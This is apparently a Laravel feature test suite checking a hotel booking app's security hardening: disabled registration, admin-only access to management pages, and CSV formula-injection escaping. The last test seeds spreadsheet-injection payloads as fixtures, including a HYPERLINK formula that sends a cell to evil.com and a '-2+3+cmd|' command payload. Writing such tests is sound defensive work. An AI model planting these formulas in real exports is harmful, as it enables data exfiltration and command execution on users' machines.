<?php

namespace Tests\Feature;

use App\Models\Booking;
use App\Models\Customer;
use App\Models\Department;
use App\Models\Organization;
use App\Models\Room;
use App\Models\RoomType;
use App\Models\User;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Tests\TestCase;

class SecurityHardeningTest extends TestCase
{
    use RefreshDatabase;

    public function test_public_registration_is_disabled(): void
    {
        $response = $this->get('/register');
        $response->assertStatus(404);

        $postResponse = $this->post('/register', [
            'name' => 'Attacker',
            'email' => 'attacker@test.com',
            'password' => 'Password123!',
            'password_confirmation' => 'Password123!',
        ]);
        $postResponse->assertStatus(404);
        $this->assertGuest();
    }

    public function test_non_admin_cannot_access_user_management(): void
    {
        $dept = Department::create(['name' => 'Housekeeping']);
        $user = User::factory()->create(['department_id' => $dept->id]);

        $response = $this->actingAs($user)->get(route('users.index'));
        $response->assertStatus(403);

        $postResponse = $this->actingAs($user)->post(route('users.store'), [
            'name' => 'New User',
            'email' => 'newuser@test.com',
            'password' => 'password',
            'password_confirmation' => 'password',
            'department_id' => $dept->id,
            'role' => 'admin',
        ]);
        $postResponse->assertStatus(403);
    }

    public function test_non_admin_cannot_access_department_management(): void
    {
        $dept = Department::create(['name' => 'Housekeeping']);
        $user = User::factory()->create(['department_id' => $dept->id]);

        $response = $this->actingAs($user)->get(route('departments.index'));
        $response->assertStatus(403);
    }

    public function test_non_admin_cannot_access_audit_logs(): void
    {
        $dept = Department::create(['name' => 'Housekeeping']);
        $user = User::factory()->create(['department_id' => $dept->id]);

        $response = $this->actingAs($user)->get(route('audit-logs.index'));
        $response->assertStatus(403);
    }

    public function test_csv_export_sanitizes_formula_injection(): void
    {
        $dept = Department::create(['name' => 'Management']);
        $admin = User::factory()->create(['department_id' => $dept->id]);

        $org = Organization::create([
            'name' => '=HYPERLINK("http://evil.com?leak="&A1)',
            'phone' => '0241234567',
        ]);

        $customer = Customer::create([
            'name' => '=SUM(A1:A10)',
            'phone' => '+1234567890',
            'email' => '-2+3+cmd|',
            'type' => 'organization',
            'organization_id' => $org->id,
            'is_active' => true,
        ]);

        $roomType = RoomType::create([
            'name' => 'Executive Suite',
            'price_per_night' => 300.00,
            'is_active' => true,
        ]);

        $room = Room::create([
            'room_number' => '501',
            'room_type_id' => $roomType->id,
            'status' => 'occupied',
            'is_active' => true,
        ]);

        Booking::create([
            'booking_number' => 'BK-CSVSECURITY',
            'customer_id' => $customer->id,
            'room_id' => $room->id,
            'created_by' => $admin->id,
            'check_in_date' => '2026-10-01',
            'check_out_date' => '2026-10-05',
            'nights' => 4,
            'room_charge' => 1200.00,
            'adults' => 1,
            'status' => 'checked_in',
        ]);

        $response = $this->actingAs($admin)->get(route('reports.customers.export'));
        $response->assertStatus(200);

        $content = $response->streamedContent();

        // Ensure leading malicious formula characters are escaped with a single quote prefix
        $this->assertStringContainsString("'=SUM(A1:A10)", $content);
        $this->assertStringContainsString("'-2+3+cmd|", $content);
        $this->assertStringContainsString("'=HYPERLINK", $content);
    }
}
